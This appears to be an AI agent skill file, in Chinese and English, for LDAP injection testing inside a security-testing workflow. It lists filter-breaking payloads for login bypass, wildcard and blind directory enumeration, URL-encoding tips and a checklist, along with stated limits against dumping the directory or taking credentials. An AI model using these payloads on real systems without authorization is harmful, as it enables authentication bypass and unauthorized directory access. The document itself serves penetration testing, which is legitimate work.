---
name: ldap-injection
description: >-
  LDAP injection testing. Use when user input flows into an LDAP search filter
  (directory-auth login, AD/LDAP user lookup, `(uid=$u)` style filters) without
  escaping, allowing authentication bypass or directory enumeration.
---

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。

> **本类 secbrowser 验证思路**：LDAP 过滤器语法 `(&(uid=$u)(objectClass=person))` 与 SQL/ XPath 同构但**括号与通配符是武器**。① 找 LDAP 语境：企业 SSO/AD 登录、内部目录查询、用 `*` 能列举。② 测：`*` 列举全部 → 通配绕过；过滤器破坏 `)(uid=*))(&(1=1` 登录绕过；盲注 `)(uid=*` 探测属性。③ 判定：登录绕过成功、或列举出非授权条目——**单点 `*` 返回多条目需确认是注入而非业务默认**。④ 红线：只验证认证绕过/属性读取，**不枚举整个目录树落盘**、不提取凭据。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查
- 触发关键词：AD/LDAP 登录、目录查询、`(uid=`、`(cn=`、`objectClass`、`*`
- 核心检测：
```text
*                       # 通配，列举匹配全部
)(uid=*))(&(1=1          # 破坏过滤器，登录绕过
admin*)(uid=*            # 枚举特定前缀条目
```
- 验证要点：
  - `*` 作用户名能否返回多个/全部用户（通配绕过）
  - 登录框：`*)(uid=*))(&(1=1` 能否绕过口令
  - 盲注：`)(uid=a*))(&(1=1` 二分枚举属性值
  - 注意 LDAP 特殊字符需 URL 编码：`*`→`%2a`、`(`→`%28`、`)`→`%29`

# SKILL: LDAP Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: LDAP injection = unescaped input into a search filter like `(&(uid=$u)(objectClass=person))`. Enables auth bypass and directory enumeration via filter metacharacters `* ( ) | & !`. Common behind enterprise SSO / AD login and internal directory lookups.

## 1. CORE CONCEPT

LDAP 过滤器由特殊字符构成：`&`(与) `|`(或) `!`(非) `*`(通配) `(` `)`。用户输入拼进 `(&(uid=$u)(pwd=$p))` 时：
- `*` 可匹配任意 → **列举全部** / 通配绕过
- 额外 `)(...)` 可**破坏/附加过滤器** → 认证绕过
- 与 SQLi 同构，但**无注释、通配符是核心武器**

## 2. DETECTION & PAYLOADS

### Wildcard enumeration
```text
*                 # username -> returns all matching entries (bypass auth)
```

### Filter bypass (auth)
```text
)(uid=*))(&(1=1          # closes original filter, adds always-true clause
)(|(uid=admin)(uid=*))    # OR admin or anything
```

### Blind enumeration
```text
admin*)(uid=a*))(&(1=1   # confirm prefix 'a' exists, binary-search values
)(mail=*@target.com)      # probe attribute values
```

## 3. TESTING CHECKLIST
```
□ 入口确认是 LDAP/AD 语境（SSO、目录查询、返回 500/异常于特殊字符）
□ * 能否列举全部（通配绕过）
□ 登录框：)(uid=*))(&(1=1 能否绕过口令
□ 盲注：前缀二分枚举属性值
□ 特殊字符 URL 编码（* ( ) 必编码）
□ 单个属性 vs 多值过滤器都试
```

> 判定硬门槛：必须有**可稳定复现**的登录绕过或越权列举；业务默认返回多条目需排除。红线：只验证绕过/读取，**不枚举整树落盘、不提取凭据**。
